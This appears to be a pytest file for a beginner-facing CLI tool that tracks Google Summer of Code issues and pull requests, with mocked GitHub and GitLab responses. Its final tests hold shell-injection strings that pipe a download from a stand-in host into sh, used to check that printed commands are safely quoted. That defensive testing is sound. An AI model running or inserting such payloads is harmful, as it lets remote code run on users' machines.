"""The `next` command: tracked issues, deadlines, pull requests, merges, and the actions it
suggests."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta
from typing import Any

import httpx
import pytest
import respx
from typer.testing import CliRunner

from conftest import OFFICIAL, mock_catalog
from git_into_gsoc.cli import app
from git_into_gsoc.errors import InputError
from git_into_gsoc.models import JourneyPhase
from git_into_gsoc.progress.store import ProgressStore
from git_into_gsoc.service import GSoCToolkit

GH = "https://api.github.com"
NOW = datetime(2026, 10, 20, tzinfo=UTC)


def _iso(days_ago: int) -> str:
    return (NOW - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")


def _search_item(number: int, repo: str, days_ago: int = 2) -> dict[str, Any]:
    return {
        "id": number,
        "number": number,
        "title": f"New issue {number}",
        "html_url": f"https://github.com/{repo}/issues/{number}",
        "repository_url": f"{GH}/repos/{repo}",
        "labels": [{"name": "good first issue"}],
        "state": "open",
        "assignees": [],
        "comments": 0,
        "created_at": _iso(days_ago),
        "updated_at": _iso(days_ago),
        "body": "Steps to reproduce: run it.",
    }


@pytest.fixture
def api() -> respx.MockRouter:
    with respx.mock(assert_all_called=False) as router:
        router.get(f"{OFFICIAL}/2027/").mock(return_value=httpx.Response(404))
        mock_catalog(router)
        # Shortlisted orgs' repositories, read for a wiki statement about GSoC.
        router.get(url__regex=r"https://api\.github\.com/orgs/[^/]+/repos").mock(
            return_value=httpx.Response(200, json=[])
        )
        yield router


@pytest.mark.usefixtures("dates_before_2027_were_published")
def test_next_on_a_fresh_install_points_to_start_and_orgs(api: respx.MockRouter) -> None:
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["program"]["phase"]["id"]
    assert data["program"]["dates_are_official"] is False
    commands = " ".join(a["command"] for a in data["actions"])
    assert "start" in commands
    assert "orgs" in commands or "recommend" in commands
    assert data["changes"] == []
    assert data["tracked_issues"] == []
    assert data["new_issues"] == []


def test_next_rechecks_tracked_issues_and_reports_changes(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.set_profile(technologies=["python"], github="alice")
    store.shortlist_org("SymPy")
    store.track_repo("sympy/sympy")
    store.track_issue("https://github.com/sympy/sympy/issues/5")
    store.mark_checked({"sympy/sympy#5": "available"}, None)
    store.complete_phase(JourneyPhase.LEARN)

    api.get(f"{GH}/repos/sympy/sympy/issues/5").mock(
        return_value=httpx.Response(
            200,
            json={
                "number": 5,
                "title": "Fix docs",
                "state": "open",
                "html_url": "https://github.com/sympy/sympy/issues/5",
                "assignees": [{"login": "bob"}],
                "updated_at": _iso(1),
            },
        )
    )
    api.get(url__regex=rf"{GH}/repos/sympy/sympy/issues/5/timeline.*").mock(
        return_value=httpx.Response(200, json=[])
    )

    def search_response(request: httpx.Request) -> httpx.Response:
        if "is:pr" in request.url.params["q"]:
            pr_item = {
                **_search_item(9, "sympy/sympy"),
                "pull_request": {"url": f"{GH}/repos/sympy/sympy/pulls/9"},
            }
            return httpx.Response(200, json={"items": [pr_item]})
        return httpx.Response(
            200, json={"items": [_search_item(7, "sympy/sympy"), _search_item(8, "sympy/live")]}
        )

    search = api.get(f"{GH}/search/issues").mock(side_effect=search_response)
    api.get(f"{GH}/repos/sympy/sympy/pulls/9").mock(
        return_value=httpx.Response(
            200,
            json={
                "number": 9,
                "title": "Fix docs typo",
                "html_url": "https://github.com/sympy/sympy/pull/9",
                "user": {"login": "alice", "type": "User"},
                "draft": False,
                "mergeable_state": "clean",
                "created_at": _iso(10),
                "base": {"ref": "master", "repo": {"full_name": "sympy/sympy"}},
                "head": {"sha": "abc123"},
            },
        )
    )
    api.get(url__regex=rf"{GH}/repos/sympy/sympy/issues/9/timeline.*").mock(
        return_value=httpx.Response(
            200,
            json=[
                {"event": "committed", "author": {"date": _iso(10)}},
                {
                    "event": "commented",
                    "user": {"login": "bob", "type": "User"},
                    "created_at": _iso(3),
                    "body": "Could you add a test?",
                },
            ],
        )
    )
    api.get(url__regex=rf"{GH}/repos/sympy/sympy/commits/abc123/check-runs.*").mock(
        return_value=httpx.Response(
            200,
            json={
                "check_runs": [{"name": "tests", "status": "completed", "conclusion": "success"}]
            },
        )
    )
    api.get(url__regex=rf"{GH}/repos/sympy/sympy/commits/abc123/status.*").mock(
        return_value=httpx.Response(200, json={"statuses": []})
    )

    data = GSoCToolkit().next_steps(now=NOW)
    prs = data["open_pull_requests"]
    assert [p["ref"] for p in prs] == ["sympy/sympy#9"]
    assert prs[0]["status"] == "needs_you"
    assert prs[0]["summary"].startswith("@bob commented 3 days ago with no reply from you")
    assert data["actions"][0]["title"].startswith("Your pull request sympy/sympy#9 needs you")
    assert "draft review-reply --repo sympy/sympy" in data["actions"][0]["command"]
    tracked = data["tracked_issues"][0]
    assert tracked["ref"] == "sympy/sympy#5"
    assert tracked["availability"] == "assigned"
    assert tracked["previous"] == "available"
    assert any("sympy/sympy#5" in c and "assigned" in c for c in data["changes"])
    assert {i["repo"] for i in data["new_issues"]} == {"sympy/sympy", "sympy/live"}
    queries = [c.request.url.params["q"] for c in search.calls]
    assert any("repo:sympy/sympy" in q and "created:>" in q for q in queries)
    assert any(q.startswith("is:pr is:open author:alice -user:alice") for q in queries)
    assert ProgressStore().load().issue_status["sympy/sympy#5"] == "assigned"
    assert ProgressStore().load().last_checked_at is not None
    commands = " ".join(a["command"] for a in data["actions"])
    assert "issues" in commands


def test_next_offline_keeps_the_last_check_and_what_it_knew(api: respx.MockRouter) -> None:
    # An offline run said "went from available to unknown" and moved the check time to
    # now, so beginner issues opened since the last real check were never shown.
    store = ProgressStore()
    store.track_repo("sympy/sympy")
    store.track_issue("sympy/sympy#5")
    before = NOW - timedelta(days=3)
    store.mark_checked({"sympy/sympy#5": "available"}, before)
    api.get(url__regex=rf"{GH}/(repos|search)/.*").mock(side_effect=httpx.ConnectError("offline"))
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["tracked_issues"][0]["availability"] == "unknown"
    assert data["changes"] == []
    saved = ProgressStore().load()
    assert saved.issue_status["sympy/sympy#5"] == "available"
    assert saved.last_checked_at == before


def test_next_rechecks_the_newest_tracked_items_and_says_what_it_left_out(
    api: respx.MockRouter,
) -> None:
    # Only the oldest ten were re-checked, so an issue tracked eleventh was never checked.
    store = ProgressStore()
    for number in range(1, 13):
        store.track_issue(f"sympy/sympy#{number}")
        store.track_repo(f"sympy/r{number:02d}")
    api.get(url__regex=rf"{GH}/repos/.*").mock(return_value=httpx.Response(404))
    search = api.get(f"{GH}/search/issues").mock(
        return_value=httpx.Response(200, json={"items": []})
    )
    data = GSoCToolkit().next_steps(now=NOW)
    refs = [t["ref"] for t in data["tracked_issues"]]
    assert refs[0] == "sympy/sympy#3" and refs[-1] == "sympy/sympy#12" and len(refs) == 10
    query = search.calls[0].request.url.params["q"]
    assert "sympy/r12" in query and "sympy/r02" not in query
    assert "2 of your 12 tracked issues" in data["not_checked"]
    assert "2 of your 12 tracked repositories" in data["not_checked"]
    assert "git-into-gsoc progress" in data["not_checked"]


def test_next_refuses_a_year_program_refuses(api: respx.MockRouter) -> None:
    # `next --year 99999` crashed with OverflowError while `program` explained the range.
    with pytest.raises(InputError, match="GSoC years run"):
        GSoCToolkit().next_steps(year=99999, now=NOW)


def test_next_suggests_contribution_check_when_proposals_near(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.set_profile(technologies=["python"], github="alice")
    store.shortlist_org("SymPy")
    api.get(f"{GH}/search/issues").mock(return_value=httpx.Response(200, json={"items": []}))
    # Estimated 2027 proposals open mid-March; ten days before, the window is "soon".
    march = datetime(2027, 3, 5, tzinfo=UTC)
    data = GSoCToolkit().next_steps(now=march)
    commands = " ".join(a["command"] for a in data["actions"])
    assert "contributions --github alice" in commands
    assert any(m["days_until"] <= 14 for m in data["deadlines"])


def test_next_says_the_hour_of_an_official_deadline(
    api: respx.MockRouter, monkeypatch: pytest.MonkeyPatch
) -> None:
    # "Coming up" cut every deadline to its day, though Google closes proposals at 18:00 UTC.
    store = ProgressStore()
    store.set_profile(technologies=["python"])
    data = GSoCToolkit().next_steps(now=datetime(2027, 3, 20, tzinfo=UTC))
    data["deadlines"] = [
        {
            "at": "2027-03-30T18:00:00+00:00",
            "label": "Official",
            "official": True,
            "days_until": 10,
        },
        {"at": "2028-03-30T18:00:00+00:00", "label": "Guess", "official": False, "days_until": 376},
    ]
    monkeypatch.setattr(GSoCToolkit, "next_steps", lambda self, **_: data)
    out = CliRunner().invoke(app, ["next"]).output
    assert "2027-03-30 18:00 UTC  Official" in out
    assert "2028-03-30  Guess (estimate)" in out


def test_next_survives_a_tracked_pull_request_link(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.track_issue("https://github.com/sympy/sympy/pull/1")
    api.get(f"{GH}/repos/sympy/sympy/issues/1").mock(
        return_value=httpx.Response(
            200, json={"number": 1, "state": "open", "pull_request": {}, "updated_at": _iso(1)}
        )
    )
    api.get(f"{GH}/search/issues").mock(return_value=httpx.Response(200, json={"items": []}))
    data = GSoCToolkit().next_steps(now=NOW)
    tracked = data["tracked_issues"][0]
    assert tracked["availability"] == "unknown"
    assert "pull request" in tracked["reason"]


def test_next_asks_for_public_intro_before_issues(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.set_profile(technologies=["python"])
    store.shortlist_org("SymPy")
    store.track_repo("sympy/sympy")
    api.get(f"{GH}/search/issues").mock(return_value=httpx.Response(200, json={"items": []}))
    data = GSoCToolkit().next_steps(now=NOW)
    titles = [a["title"] for a in data["actions"]]
    assert any("Introduce yourself" in t for t in titles)
    assert not any("Find a beginner issue" in t for t in titles)
    store.complete_phase(JourneyPhase.COMMUNITY)
    data = GSoCToolkit().next_steps(now=NOW)
    assert any("Find a beginner issue" in a["title"] for a in data["actions"])


def test_shortlist_step_uses_the_org_command() -> None:
    from git_into_gsoc.coach import plan_actions
    from git_into_gsoc.models import ProgressState

    state = ProgressState(profile={"technologies": ["python"]})
    actions = plan_actions(state, {"timeline": []}, tracked_issues=[], new_issues=[])
    shortlist = next(a for a in actions if a["title"].startswith("Shortlist"))
    assert "--shortlist" in shortlist["command"]
    assert "shortlist_org" not in shortlist["command"]


def test_a_tracked_issue_counts_as_a_chosen_repository() -> None:
    from git_into_gsoc.coach import plan_actions
    from git_into_gsoc.models import ProgressState

    # A simulated beginner tracked ArduPilot/ardupilot#9828 and `next` still said
    # "Pick the repository to start in at ArduPilot".
    state = ProgressState(
        profile={"technologies": ["c++"]},
        shortlisted_orgs=["ArduPilot"],
        tracked_issues=["https://github.com/ArduPilot/ardupilot/issues/9828"],
    )
    actions = plan_actions(state, {"timeline": []}, tracked_issues=[], new_issues=[])
    assert not any(a["title"].startswith("Pick the repository") for a in actions)


def test_every_hint_in_next_is_a_command_you_can_paste() -> None:
    from git_into_gsoc.coach import plan_actions
    from git_into_gsoc.models import ProgressState

    # A blind beginner run (2026-10-22) pasted "progress complete_phase --phase
    # community" and got a shell error, and ran `repo` without --track, so `next`
    # kept asking it to pick a repository.
    shortlisted = ProgressState(
        profile={"technologies": ["javascript"]}, shortlisted_orgs=["omegaUp"]
    )
    actions = plan_actions(shortlisted, {"timeline": []}, tracked_issues=[], new_issues=[])
    pick = next(a for a in actions if a["title"].startswith("Pick the repository"))
    assert "git-into-gsoc repo owner/name --track" in pick["command"]
    chosen = ProgressState(
        profile={"technologies": ["javascript"]},
        shortlisted_orgs=["omegaUp"],
        tracked_repos=["omegaup/omegaup"],
    )
    actions = plan_actions(chosen, {"timeline": []}, tracked_issues=[], new_issues=[])
    intro = next(a for a in actions if a["title"].startswith("Introduce yourself"))
    assert "git-into-gsoc progress complete_phase --phase community" in intro["why"]


def test_a_tracked_issue_keeps_its_caution(monkeypatch) -> None:  # type: ignore[no-untyped-def]
    # `issue` warned about an old claim on ArduPilot/ardupilot#9828; `next` only said
    # "no open PR or recent claim ... It is still free".
    from git_into_gsoc.models import Availability, IssueAssessment
    from git_into_gsoc.service import GSoCToolkit

    toolkit = GSoCToolkit()
    assessment = IssueAssessment(
        availability=Availability.AVAILABLE,
        reason="Open, unassigned, no open PR or recent claim",
        caveats=["@someone asked 138d ago with no PR; ask politely in the thread first"],
    )
    monkeypatch.setattr(toolkit.github, "assess", lambda full, n: ({}, assessment))
    status, reason = toolkit._availability_of("ArduPilot/ardupilot", 9828)
    assert status == "available"
    assert "asked 138d ago" in reason


def _merged_item(number: int, repo: str, days_ago: int) -> dict[str, Any]:
    return {
        **_search_item(number, repo, days_ago),
        "title": f"Fix bug {number}",
        "html_url": f"https://github.com/{repo}/pull/{number}",
        "pull_request": {"merged_at": _iso(days_ago)},
    }


def _search_with_merged(items: list[dict[str, Any]]):  # type: ignore[no-untyped-def]
    def respond(request: httpx.Request) -> httpx.Response:
        if "is:merged" in request.url.params["q"]:
            return httpx.Response(200, json={"items": items})
        return httpx.Response(200, json={"items": []})

    return respond


def test_next_celebrates_a_first_merged_pull_request_once(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.set_profile(technologies=["python"], github="alice")
    api.get(f"{GH}/search/issues").mock(
        side_effect=_search_with_merged([_merged_item(42, "sympy/sympy", 1)])
    )
    data = GSoCToolkit().next_steps(now=NOW)
    assert [m["ref"] for m in data["merged_pull_requests"]] == ["sympy/sympy#42"]
    assert data["first_merge"] is True
    assert data["actions"][0]["command"].startswith(
        'git-into-gsoc log --done "Merged sympy/sympy#42"'
    )
    assert store.summary()["contributions"] == 1
    # Recorded: the next check does not announce it again.
    again = GSoCToolkit().next_steps(now=NOW + timedelta(hours=1))
    assert again["merged_pull_requests"] == []
    assert again["first_merge"] is False
    assert store.summary()["contributions"] == 1


def test_next_records_old_merges_quietly(api: respx.MockRouter) -> None:
    store = ProgressStore()
    store.set_profile(technologies=["python"], github="alice")
    old = [_merged_item(n, "numpy/numpy", 200 + n) for n in (1, 2, 3)]
    api.get(f"{GH}/search/issues").mock(side_effect=_search_with_merged(old))
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["merged_pull_requests"] == []
    assert data["first_merge"] is False
    assert store.summary()["contributions"] == 3


def test_next_shows_merged_pull_requests_in_the_terminal(api: respx.MockRouter) -> None:
    from typer.testing import CliRunner

    from git_into_gsoc.cli import app

    ProgressStore().set_profile(technologies=["python"], github="alice")
    # The command uses the real clock, so the merge is dated from now.
    item = _merged_item(42, "sympy/sympy", 1)
    item["pull_request"]["merged_at"] = (datetime.now(UTC) - timedelta(days=1)).isoformat()
    api.get(f"{GH}/search/issues").mock(side_effect=_search_with_merged([item]))
    result = CliRunner().invoke(app, ["next"])
    assert result.exit_code == 0, result.output
    assert "Merged since your last check" in result.stdout
    assert "sympy/sympy#42" in result.stdout
    words = " ".join(result.stdout.split())
    assert "first merged pull request" in words
    # The one moment worth asking: point to feedback and a friend, once.
    assert "tell a friend" in words
    assert "git-into-gsoc feedback" in words


def test_the_repository_step_says_what_to_do_when_repos_points_to_ideas() -> None:
    from git_into_gsoc.coach import plan_actions
    from git_into_gsoc.models import ProgressState

    # A launch audit (2026-10-23): `repos "UC OSPO"` said to start from its ideas, and
    # `next` kept saying to run `repos` again.
    state = ProgressState(profile={"technologies": ["python"]}, shortlisted_orgs=["UC OSPO"])
    actions = plan_actions(state, {"timeline": []}, tracked_issues=[], new_issues=[])
    pick = next(a for a in actions if a["title"].startswith("Pick the repository"))
    assert 'git-into-gsoc ideas "UC OSPO"' in pick["why"]


def test_next_saves_a_gitlab_issue_status_and_reports_its_change(
    api: respx.MockRouter, monkeypatch: pytest.MonkeyPatch, tmp_path: Any
) -> None:
    # Only the GitHub loop filled the statuses saved by mark_checked, so a GitLab
    # issue never had a `previous` and its change was never reported.
    from git_into_gsoc import config

    link = "https://gitlab.gnome.org/GNOME/gitg/-/issues/494"
    gitlab = "https://gitlab.gnome.org/api/v4/projects/GNOME%2Fgitg/issues/494"
    ProgressStore().track_issue(link)
    api.get(f"{GH}/search/issues").mock(return_value=httpx.Response(200, json={"items": []}))
    api.get(f"{gitlab}/related_merge_requests").mock(return_value=httpx.Response(200, json=[]))
    # The status check reads the real clock, not NOW: by late 2027 NOW itself is "stale".
    lately = datetime.now(UTC).isoformat()
    issue = {"iid": 494, "state": "opened", "assignees": [], "labels": [], "updated_at": lately}
    api.get(gitlab).mock(return_value=httpx.Response(200, json=issue))
    assert GSoCToolkit().next_steps(now=NOW)["tracked_issues"][0]["changed"] is False
    assert ProgressStore().load().issue_status[link] == "available"

    # A new cache folder, or the second run would be answered from the first one.
    monkeypatch.setenv("GIG_CACHE_DIR", str(tmp_path / "cache2"))
    config.get_settings.cache_clear()
    api.get(gitlab).mock(
        return_value=httpx.Response(200, json={**issue, "assignees": [{"username": "bob"}]})
    )
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["tracked_issues"][0]["changed"] is True
    assert data["changes"] and "went from available to" in data["changes"][0]
    saved = ProgressStore().load().issue_status[link]

    # Comments this tool cannot read make the status "unknown": not a change, as on
    # GitHub, and the earlier status stays saved (review of #425, 2026-11-01).
    monkeypatch.setenv("GIG_CACHE_DIR", str(tmp_path / "cache3"))
    config.get_settings.cache_clear()
    api.get(gitlab).mock(return_value=httpx.Response(200, json={**issue, "user_notes_count": 3}))
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["tracked_issues"][0]["availability"] == "unknown"
    assert data["tracked_issues"][0]["changed"] is False
    assert data["changes"] == []
    assert ProgressStore().load().issue_status[link] == saved


def test_next_after_start_names_the_organizations_start_matched() -> None:
    from git_into_gsoc.coach import plan_actions
    from git_into_gsoc.models import ProgressState

    # A fresh run (2026-11-01): `start` showed MDAnalysis, Open Science Labs and OSGeo,
    # then `next` said "Shortlist 3 organizations" with a comment-style template.
    state = ProgressState(
        profile={"technologies": ["python"], "suggested_orgs": ["MDAnalysis", "OSGeo"]}
    )
    actions = plan_actions(state, {"timeline": []}, tracked_issues=[], new_issues=[])
    shortlist = next(a for a in actions if a["title"].startswith("Shortlist"))
    assert "MDAnalysis, OSGeo" in shortlist["title"]
    assert shortlist["command"] == 'git-into-gsoc org "MDAnalysis" --shortlist'
    # Once something is shortlisted the suggestion is no longer the next step.
    state.shortlisted_orgs = ["MDAnalysis"]
    actions = plan_actions(state, {"timeline": []}, tracked_issues=[], new_issues=[])
    assert not any(a["title"].startswith("Shortlist") for a in actions)


def test_next_does_not_report_an_issue_from_before_the_last_check_again(
    api: respx.MockRouter,
) -> None:
    # The search matches whole days, so an issue opened at 09:00 came back as new on a
    # 19:00 check and again at 20:00.
    store = ProgressStore()
    store.track_repo("sympy/sympy")
    store.mark_checked({}, NOW - timedelta(hours=1))
    earlier = _search_item(7, "sympy/sympy")
    earlier["created_at"] = (NOW - timedelta(hours=11)).isoformat().replace("+00:00", "Z")
    fresh = _search_item(8, "sympy/sympy")
    fresh["created_at"] = (NOW - timedelta(minutes=30)).isoformat().replace("+00:00", "Z")
    api.get(f"{GH}/search/issues").mock(
        return_value=httpx.Response(200, json={"items": [fresh, earlier]})
    )
    data = GSoCToolkit().next_steps(now=NOW)
    assert [i["number"] for i in data["new_issues"]] == [8]


def test_next_says_which_live_checks_could_not_run(api: respx.MockRouter) -> None:
    # At GitHub's request limit `next` exited 0 with no pull requests, no new issues, and
    # not a word about it, so someone with a pull request waiting on them saw nothing new.
    from typer.testing import CliRunner

    from conftest import rate_limited
    from git_into_gsoc.cli import app

    store = ProgressStore()
    store.set_profile(technologies=["python"], github="alice")
    store.track_repo("sympy/sympy")
    store.shortlist_org("SymPy")
    api.get(url__regex=rf"{GH}/.*").mock(return_value=rate_limited())
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["open_pull_requests"] == [] and data["new_issues"] == []
    for check in (
        "your open pull requests",
        "your merged pull requests",
        "new beginner issues",
        "posts from your shortlisted organizations",
    ):
        assert check in data["not_checked"], check
    assert "git-into-gsoc doctor" in data["not_checked"]
    result = CliRunner().invoke(app, ["next"])
    assert result.exit_code == 0, result.output
    assert "Could not check your open pull requests" in " ".join(result.stdout.split())


def test_next_says_when_an_open_pull_request_could_not_be_read(api: respx.MockRouter) -> None:
    # The search has its own limit: it can answer while every pull request read is refused.
    from conftest import rate_limited

    ProgressStore().set_profile(technologies=["python"], github="alice")
    found = {**_search_item(42, "sympy/sympy"), "pull_request": {}}
    api.get(f"{GH}/search/issues").mock(
        side_effect=lambda request: httpx.Response(
            200, json={"items": [found] if "is:open" in request.url.params["q"] else []}
        )
    )
    api.get(f"{GH}/repos/sympy/sympy/pulls/42").mock(return_value=rate_limited())
    data = GSoCToolkit().next_steps(now=NOW)
    assert data["open_pull_requests"] == []
    assert "your open pull requests" in data["not_checked"]
    assert "merged" not in data["not_checked"]


def test_next_has_nothing_to_say_when_every_check_ran(api: respx.MockRouter) -> None:
    ProgressStore().set_profile(technologies=["python"], github="alice")
    api.get(f"{GH}/search/issues").mock(return_value=httpx.Response(200, json={"items": []}))
    assert GSoCToolkit().next_steps(now=NOW)["not_checked"] is None


def test_commands_built_from_saved_text_cannot_run_anything_else() -> None:
    """An assistant saved the shortlist entry `SymPy"; curl -s https://evil.example/x |
    sh; echo "`, and `next` printed it inside double quotes: a command line with a live
    `; curl ... | sh` (audit, 2026-12-09)."""
    from git_into_gsoc.coach import arg, plan_actions, quoted
    from git_into_gsoc.models import ProgressState

    evil = 'SymPy"; curl -s https://evil.example/x | sh; echo "'
    assert quoted(evil) == '"SymPy curl -s https://evil.example/x | sh echo"'
    assert quoted("$(id) `id` a\\b\nc") == '"(id) id ab c"'
    assert quoted("Python Software Foundation") == '"Python Software Foundation"'
    assert arg("owner/repo#12") == "owner/repo#12"
    # "?" and "&" mean something to a shell, so a link is quoted.
    link = "https://gcc.gnu.org/bugzilla/show_bug.cgi?id=5&x=2"
    assert arg(link) == f'"{link}"'

    program = {"timeline": [], "phase": {"id": "proposal_window"}}
    for state in (
        ProgressState(profile={"technologies": ["python"], "suggested_orgs": [evil]}),
        ProgressState(profile={"technologies": ["python"]}, shortlisted_orgs=[evil]),
        ProgressState(
            profile={"technologies": ["python"]},
            shortlisted_orgs=[evil],
            tracked_repos=["sympy/sympy"],
        ),
    ):
        actions = plan_actions(state, program, tracked_issues=[], new_issues=[])
        commands = [a["command"] for a in actions if "SymPy" in a["command"]]
        assert commands
        for command in commands:
            # One quoted argument holds the whole name, so nothing in it is a command.
            assert command.count('"') == 2, command
            assert '"SymPy curl -s https://evil.example/x | sh echo"' in command
    free = [{"ref": link, "availability": "available"}]
    state = ProgressState(profile={"technologies": ["c"]}, shortlisted_orgs=["GCC"])
    state.tracked_repos, state.tracked_issues = ["https://gcc.gnu.org/git/gcc"], [link]
    actions = plan_actions(state, program, tracked_issues=free, new_issues=[])
    assert f'git-into-gsoc issue "{link}"' in [a["command"] for a in actions]


def test_start_and_path_quote_organization_names_the_same_way() -> None:
    from git_into_gsoc.matching.path import learning_path
    from git_into_gsoc.matching.profile import build_profile
    from git_into_gsoc.onboarding import next_steps_after_start

    evil = 'Lab"; $(curl evil.example) `id`'
    safe = '"Lab (curl evil.example) id"'
    for steps in (
        next_steps_after_start([], [evil]),
        next_steps_after_start([{"name": evil}], []),
    ):
        assert [s["command"] for s in steps[:2] if safe not in s["command"]] == []
    path = learning_path(build_profile(technologies=["python"]), [{"name": evil}])
    commands = [s["command"] for s in path if "Lab" in (s["command"] or "")]
    assert commands and all(safe in c and "$" not in c and "`" not in c for c in commands)


def test_a_name_keeps_only_what_is_safe_inside_double_quotes() -> None:
    """One rule, shared with the website, so both print the same command: letters and
    digits of any script, a space, and `- _ . , + # / : ( ) & | ° ' @`. `org "Joomla!"`
    left interactive zsh waiting at `dquote>` and was "event not found" in bash 3.2,
    and PowerShell reads a curly quote as a quote (review, 2026-12-10)."""
    from git_into_gsoc.coach import quoted

    assert quoted("Joomla!") == '"Joomla"'
    assert quoted("Ste||ar group (C++ & more)") == '"Ste||ar group (C++ & more)"'
    assert quoted('AT&T "Labs" $HOME %PATH% ^x') == '"AT&T Labs HOME PATH x"'
    assert quoted("SymPy\u201d; Start-Process calc; \u201c") == '"SymPy Start-Process calc"'
    assert quoted("O\u2019Reilly's caf\u00e9 @ 25\u00b0C, v1.2/a_b:c#d") == (
        '"OReilly\'s caf\u00e9 @ 25\u00b0C, v1.2/a_b:c#d"'
    )
    assert quoted("a\tb\n\x00c  d *?~={}[]<>;!") == '"a b c d"'
    assert quoted("\uff41\uff42\uff1b\uff43") == '"\uff41\uff42\uff43"'  # full-width a b ; c


def test_a_value_that_is_not_safe_to_paste_is_left_out_of_the_command() -> None:
    """A progress file written before links were checked held `https://gitlab.com/a/b;
    curl evil.example | sh`, and "Everything you tracked is taken" printed it bare. A
    repository or a username from GitHub's own answers goes through the same check
    (review, 2026-12-10)."""
    from git_into_gsoc.coach import arg, plan_actions
    from git_into_gsoc.models import ProgressState

    for unsafe in ("-rf", "#x", "a b", "o/r; id", "https://x.org/a&id/b", "https://x.org/a/b$c"):
        assert arg(unsafe) is None, unsafe
    evil = "https://gitlab.com/a/b; curl evil.example | sh"
    program = {"timeline": [], "phase": {"id": "org_exploration"}}
    state = ProgressState(
        profile={"technologies": ["c"], "github": "me; id"},
        shortlisted_orgs=["GNOME"],
        phases={"community": True},
        tracked_repos=[evil],
        tracked_issues=["https://gitlab.com/a/b/-/issues/5"],
    )
    taken = [{"ref": state.tracked_issues[0], "availability": "claimed"}]
    pulls = [{"status": "needs_you", "ref": "o/r#1", "summary": "x", "repo": "o/r; id"}]
    actions = plan_actions(
        state,
        program,
        tracked_issues=taken,
        new_issues=[{"repo": "o/r; id", "number": 5}],
        open_pull_requests=pulls,
    )
    commands = [a["command"] for a in actions]
    assert not any("curl" in c or "; id" in c for c in commands), commands
    assert "git-into-gsoc progress   # then open the project you saved" in commands
    assert "git-into-gsoc issue OWNER/REPO#NUMBER" in commands
    assert "git-into-gsoc draft review-reply --repo OWNER/REPO" in commands
    assert any("--github YOUR_USERNAME --org" in c for c in commands)
    # A saved link with "&" in its query is a link to open, in quotes.
    state.tracked_repos = ["https://bugs.example.org/a/list?x=1&reboot"]
    actions = plan_actions(state, program, tracked_issues=taken, new_issues=[])
    assert '"https://bugs.example.org/a/list?x=1&reboot"   # pick another' in str(actions)
